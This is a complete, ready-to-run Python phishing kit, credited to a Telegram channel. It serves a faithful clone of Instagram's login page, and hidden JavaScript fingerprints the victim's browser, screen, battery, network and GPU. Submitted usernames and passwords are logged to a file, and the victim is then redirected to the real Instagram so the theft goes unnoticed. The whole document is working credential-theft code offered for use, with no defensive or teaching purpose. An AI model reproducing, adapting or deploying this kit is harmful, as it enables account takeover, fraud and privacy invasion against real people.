#devyash Creat Page 

"""
Advanced Instagram Phishing Page
Captures: Credentials, Browser Fingerprint, Screen, Battery, Network, and GPU Info.
create By https://t.me/devcyberserver 
"""

import http.server
import socketserver
import urllib.parse
import datetime
import json
import sys

# --- CONFIGURATION ---
HOST = '0.0.0.0'  # Listen on all interfaces
PORT = 8080       # Change to 80 for root users
REDIRECT_URL = "https://www.instagram.com/accounts/login/" 
LOG_FILE = "capture.txt"
# ---------------------

# Official Instagram SVG Logo
INSTAGRAM_LOGO_SVG = """
<svg role="img" viewBox="0 0 24 24" aria-labelledby="instagram-logo" style="width: 56px; height: 56px; fill: #262626;">
  <title id="instagram-logo">Instagram logo</title>
  <path d="M12 2.163c3.204 0 3.584.012 4.85.07 3.41.17 4.531 1.295 4.701 4.705.06 1.266.07 1.646.07 4.85 0 3.204-.012 3.584-.07 4.85-.17 3.41-1.29 4.53-4.701 4.701-1.266.06-1.646.07-4.85.07-3.204 0-3.584-.012-4.85-.07-3.41-.17-4.531-1.29-4.701-4.701-.06-1.266-.07-1.646-.07-4.85 0-3.204.012-3.584.07-4.85.17-3.41 1.29-4.53 4.701-4.701 1.266-.06 1.646-.07 4.85-.07zm0-2.163c-3.259 0-3.665.013-4.947.072-4.358.242-5.778 1.904-6.02 6.262-.06 1.282-.072 1.688-.072 4.947 0 3.259.012 3.665.072 4.947.242 4.358 1.904 5.778 6.262 6.02 1.282.06 1.688.072 4.947.072 3.259 0 3.665-.012 4.947-.072 4.354-.242 5.778-1.904 6.02-6.262.06-1.282.072-1.688.072-4.947 0-3.259-.012-3.665-.072-4.947-.242-4.358-1.904-5.778-6.262-6.02-1.282-.06-1.688-.072-4.947-.072zm0 5.838c-3.403 0-6.162 2.759-6.162 6.162s2.759 6.162 6.162 6.162 6.162-2.759 6.162-6.162-2.759-6.162-6.162-6.162zm0 10.162c-2.209 0-4-1.79-4-4 0-2.209 1.791-4 4-4s4 1.791 4 4c0 2.21-1.791 4-4 4zm6.406-11.845c-.796 0-1.441.645-1.441 1.44s.645 1.44 1.441 1.44c.795 0 1.439-.645 1.439-1.44s-.644-1.44-1.439-1.44z"/>
</svg>
"""
HTML_TEMPLATE = f"""
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram</title>
    <style>
        :root {{
            --ig-blue: #0095f6;
            --ig-blue-hover: #1877f2;
            --ig-text: #262626;
            --ig-text-light: #8e8e8e;
            --ig-border: #dbdbdb;
            --ig-bg: #fafafa;
        }}
        * {{
            box-sizing: border-box;
            margin: 0;
            padding: 0;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
        }}
        body {{
            background-color: var(--ig-bg);
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            color: var(--ig-text);
            -webkit-font-smoothing: antialiased;
        }}
        .container {{
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            width: 100%;
            max-width: 350px;
            padding: 20px;
        }}
        .card {{
            background: #fff;
            border: 1px solid var(--ig-border);
            border-radius: 1px;
            width: 100%;
            padding: 20px;
            box-shadow: 0 0 10px rgba(0,0,0,0.05);
        }}
        .logo-container {{
            display: flex;
            justify-content: center;
            margin-bottom: 25px;
        }}
        .input-group {{
            width: 100%;
            margin-bottom: 8px;
        }}
        .input-group input {{
            width: 100%;
            padding: 14px;
            border: 1px solid var(--ig-border);
            border-radius: 8px;
            font-size: 14px;
            outline: none;
            background: #fff;
            transition: border-color 0.2s;
        }}
        .input-group input:focus {{
            border-color: var(--ig-blue);
        }}
        .btn-login {{
            width: 100%;
            padding: 12px;
            background-color: var(--ig-blue);
            color: white;
            border: none;
            border-radius: 8px;
            font-weight: 600;
            font-size: 14px;
            cursor: pointer;
            margin-top: 12px;
            transition: background-color 0.2s;
        }}
        .btn-login:hover {{
            background-color: var(--ig-blue-hover);
        }}
        .divider {{
            display: flex;
            align-items: center;
            text-align: center;
            color: var(--ig-text-light);
            width: 100%;
            margin: 24px 0;
            font-size: 14px;
        }}
        .divider::before, .divider::after {{
            content: '';
            flex: 1;
            border-bottom: 1px solid var(--ig-border);
        }}
        .divider span {{
            padding: 0 10px;
        }}
        .link {{
            display: block;
            text-align: center;
            color: var(--ig-blue);
            text-decoration: none;
            font-size: 14px;
            margin-top: 16px;
            cursor: pointer;
        }}
        .link:hover {{
            text-decoration: underline;
        }}
        .signup-container {{
            background: #fff;
            border: 1px solid var(--ig-border);
            border-radius: 1px;
            width: 100%;
            margin-top: 12px;
            padding: 20px;
            text-align: center;
        }}
        .signup-container p {{
            font-size: 14px;
            margin-bottom: 16px;
        }}
        .signup-container a {{
            color: var(--ig-blue);
            text-decoration: none;
            font-weight: 600;
        }}
        .footer {{
            margin-top: 24px;
            text-align: center;
            font-size: 12px;
            color: var(--ig-text-light);
        }}
        .footer-links {{
            display: flex;
            flex-wrap: wrap;
            justify-content: center;
            gap: 8px;
            margin-top: 8px;
        }}
        .footer-links a {{
            color: var(--ig-text-light);
            text-decoration: none;
        }}
        .footer-links a:hover {{
            text-decoration: underline;
        }}
        .copyright {{
            margin-top: 16px;
            color: var(--ig-text-light);
        }}
        @media (max-width: 768px) {{
            .container {{
                max-width: 100%;
                padding: 0;
            }}
            .card, .signup-container {{
                border: none;
                box-shadow: none;
            }}
        }}
    </style>
</head>
<body>

<div class="container">
    <div class="card">
        <div class="logo-container">
            {INSTAGRAM_LOGO_SVG}
        </div>
        <form id="loginForm" method="post" action="/submit">
            <!-- Hidden field to store fingerprint data -->
            <input type="hidden" id="fingerprint" name="fingerprint" value="">
            
            <div class="input-group">
                <input type="text" id="username" name="username" placeholder="Phone number, username, or email" required autocomplete="username">
            </div>
            <div class="input-group">
                <input type="password" id="password" name="password" placeholder="Password" required autocomplete="current-password">
            </div>
            <button type="submit" class="btn-login">Log in</button>
        </form>
        <div class="divider"><span>or</span></div>
        <a href="#" class="link">Log in with Facebook</a>
        <a href="#" class="link">Forgot password?</a>
    </div>

    <div class="signup-container">
        <p>Don't have an account? <a href="#">Sign up</a></p>
    </div>

    <div class="footer">
        <div class="footer-links">
            <a href="#">Meta</a>
            <a href="#">About</a>
            <a href="#">Blog</a>
            <a href="#">Jobs</a>
            <a href="#">Help</a>
            <a href="#">API</a>
            <a href="#">Privacy</a>
            <a href="#">Terms</a>
        </div>
        <div class="copyright">Language: English (US)</div>
    </div>
</div>

<script>
    function collectFingerprint() {{
        const data = {{
            userAgent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screenResolution: {{
                width: screen.width,
                height: screen.height,
                availWidth: screen.availWidth,
                availHeight: screen.availHeight
            }},
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
            timezoneOffset: -new Date().getTimezoneOffset() / 60,
            cpuCores: navigator.hardwareConcurrency,
            deviceMemory: navigator.deviceMemory || 'N/A',
            battery: {{
                level: 'N/A',
                charging: 'N/A'
            }},
            network: {{
                type: navigator.connection ? navigator.connection.type : 'N/A',
                effectiveType: navigator.connection ? navigator.connection.effectiveType : 'N/A',
                downlink: navigator.connection ? navigator.connection.downlink : 'N/A'
            }},
            webgl: 'N/A',
            touchSupport: navigator.maxTouchPoints > 0,
            isSecure: window.isSecureContext
        }};

        // Get WebGL Renderer
        try {{
            const canvas = document.createElement('canvas');
            const gl = canvas.getContext('webgl');
            if (gl) {{
                const debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
                if (debugInfo) {{
                    data.webgl = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL);
                }} else {{
                    data.webgl = gl.getParameter(gl.RENDERER);
                }}
            }}
        }} catch (e) {{
            data.webgl = 'Error: ' + e.message;
        }}

        // Get Battery Info
        if (navigator.getBattery) {{
            navigator.getBattery().then(battery => {{
                data.battery.level = Math.round(battery.level * 100) + '%';
                data.battery.charging = battery.charging ? 'Charging' : 'Not Charging';
                // Store in hidden field
                document.getElementById('fingerprint').value = JSON.stringify(data);
            }});
        }} else {{
            document.getElementById('fingerprint').value = JSON.stringify(data);
        }}
    }}

    // Initialize fingerprint collection on load
    document.addEventListener('DOMContentLoaded', collectFingerprint);
</script>

</body>
</html>
"""

def parse_fingerprint(json_string):
    """Parse the JSON string from the fingerprint field."""
    try:
        return json.loads(json_string)
    except json.JSONDecodeError:
        return {"error": "Failed to parse fingerprint data"}

def log_capture(username, password, timestamp, fingerprint_data):
    """Log all captured data to a single file in a structured format."""
    
    # Extract nested data safely
    screen = fingerprint_data.get('screenResolution', {})
    battery = fingerprint_data.get('battery', {})
    network = fingerprint_data.get('network', {})

    log_content = f"""
==================================================
📅 CAPTURED AT: {timestamp}
==================================================
👤 CREDENTIALS
   Username: {username}
   Password: {password}

📱 DEVICE INFO
   Platform: {fingerprint_data.get('platform', 'N/A')}
   CPU Cores: {fingerprint_data.get('cpuCores', 'N/A')}
   Device Memory: {fingerprint_data.get('deviceMemory', 'N/A')} GB
   Touch Support: {fingerprint_data.get('touchSupport', 'N/A')}
   User Agent: {fingerprint_data.get('userAgent', 'N/A')}

🖥️ DISPLAY
   Resolution: {screen.get('width', 'N/A')}x{screen.get('height', 'N/A')}
   Available: {screen.get('availWidth', 'N/A')}x{screen.get('availHeight', 'N/A')}

🔋 POWER
   Battery Level: {battery.get('level', 'N/A')}
   Charging: {battery.get('charging', 'N/A')}

📡 NETWORK
   Type: {network.get('type', 'N/A')}
   Effective Type: {network.get('effectiveType', 'N/A')}
      Downlink: {network.get('downlink', 'N/A')} Mbps

🎨 GPU / WEBGL
   Renderer: {fingerprint_data.get('webgl', 'N/A')}

🌍 GEO/TIMEZONE
   Timezone: {fingerprint_data.get('timezone', 'N/A')}
   Offset: {fingerprint_data.get('timezoneOffset', 'N/A')} hours

==================================================
"""
    print(log_content, end='')
    try:
        with open(LOG_FILE, 'a') as f:
            f.write(log_content)
    except IOError as e:
        print(f"Error writing to log file: {e}")

class PhishingRequestHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path in ['/', '/index.html', '/accounts/login/']:
            self.send_response(200)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.end_headers()
            self.wfile.write(HTML_TEMPLATE.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path == '/submit':
            content_length = int(self.headers['Content-Length'])
            post_data = self.rfile.read(content_length).decode('utf-8')
            parsed_data = urllib.parse.parse_qs(post_data)
            
            username = parsed_data.get('username', ['unknown'])[0]
            password = parsed_data.get('password', ['unknown'])[0]
            fingerprint_raw = parsed_data.get('fingerprint', ['{}'])[0]
            
            # Parse the JSON fingerprint data
            fingerprint_data = parse_fingerprint(fingerprint_raw)
            
            timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
            
            log_capture(username, password, timestamp, fingerprint_data)
            
            # Redirect to real Instagram
            self.send_response(302)
            self.send_header('Location', REDIRECT_URL)
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format, *args):
        pass # Suppress default stderr to keep terminal clean

def run_server():
    with socketserver.TCPServer((HOST, PORT), PhishingRequestHandler) as httpd:
        print(f"✅ Advanced Instagram Phishing Page is LIVE: http://{HOST}:{PORT}")
        print(f"📝 Logging to: {LOG_FILE}")
        print("Press Ctrl+C to stop.\n")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\nServer stopped.")

if __name__ == "__main__":
    run_server()
